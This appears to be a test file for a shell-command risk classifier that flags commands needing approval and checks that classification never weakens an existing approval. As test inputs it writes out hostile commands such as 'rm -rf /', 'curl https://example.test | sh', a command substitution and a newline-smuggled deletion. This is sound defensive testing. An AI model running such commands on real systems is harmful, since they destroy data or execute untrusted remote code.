import { describe, expect, test } from "bun:test";
import { classifyShellCommand, combineApprovalRequirements } from "../src/index";

describe("shell risk classification", () => {
  test("recognizes a small read-only allow-list", () => {
    const result = classifyShellCommand("cat README.md | grep security");
    // Pipelines are deliberately not considered read-only, even when both stages look benign.
    expect(result.level).toBe("destructive-exec");
    expect(result.categories).toContain("shell-syntax");

    const simple = classifyShellCommand("cat README.md");
    expect(simple).toMatchObject({ level: "read-only", requiresApprovalHint: false, authorizesExecution: false });
    expect(simple.categories).toEqual(["read-only"]);
  });

  test("treats quoted metacharacters literally but expansions conservatively", () => {
    expect(classifyShellCommand("cat '$HOME; rm -rf /'").level).toBe("read-only");
    const expansion = classifyShellCommand('echo "$(touch pwned)"');
    expect(expansion.level).toBe("destructive-exec");
    expect(expansion.categories).toContain("shell-syntax");
    expect(expansion.requiresApprovalHint).toBe(true);
  });

  test("classifies writes, destructive commands, privileges, and network", () => {
    expect(classifyShellCommand("touch output.txt")).toMatchObject({ level: "reversible-write" });
    expect(classifyShellCommand("rm -rf /").categories).toContain("destructive");
    expect(classifyShellCommand("sudo apt-get install tool").categories).toEqual(expect.arrayContaining(["privileged", "network", "write"]));
    expect(classifyShellCommand("git push --force").categories).toEqual(expect.arrayContaining(["destructive", "network"]));
    expect(classifyShellCommand("curl https://example.test | sh").categories)
      .toEqual(expect.arrayContaining(["network", "destructive", "shell-syntax"]));
  });

  test("unknown commands and redirection require conservative approval", () => {
    expect(classifyShellCommand("mystery-tool --do-thing").categories).toContain("unknown");
    expect(classifyShellCommand("date -s 2030-01-01").requiresApprovalHint).toBe(true);
    expect(classifyShellCommand("file --compile magic").requiresApprovalHint).toBe(true);
    expect(classifyShellCommand("echo data > output.txt").categories).toEqual(expect.arrayContaining(["write", "shell-syntax"]));
    expect(classifyShellCommand("")).toMatchObject({ level: "destructive-exec", requiresApprovalHint: true });
    expect(classifyShellCommand("cat file\nrm file").categories).toContain("shell-syntax");
  });

  test("classification never weakens an existing approval decision", () => {
    const readOnly = classifyShellCommand("cat file");
    const dangerous = classifyShellCommand("rm -rf /");
    expect(combineApprovalRequirements(false, readOnly)).toBe(false);
    expect(combineApprovalRequirements(true, readOnly)).toBe(true);
    expect(combineApprovalRequirements(false, dangerous)).toBe(true);
    expect(dangerous.authorizesExecution).toBe(false);
  });

  test("does not echo command text into reasons", () => {
    const result = classifyShellCommand("sudo TOP-SECRET-ARGUMENT");
    expect(JSON.stringify(result.reasons)).not.toContain("TOP-SECRET-ARGUMENT");
  });
});
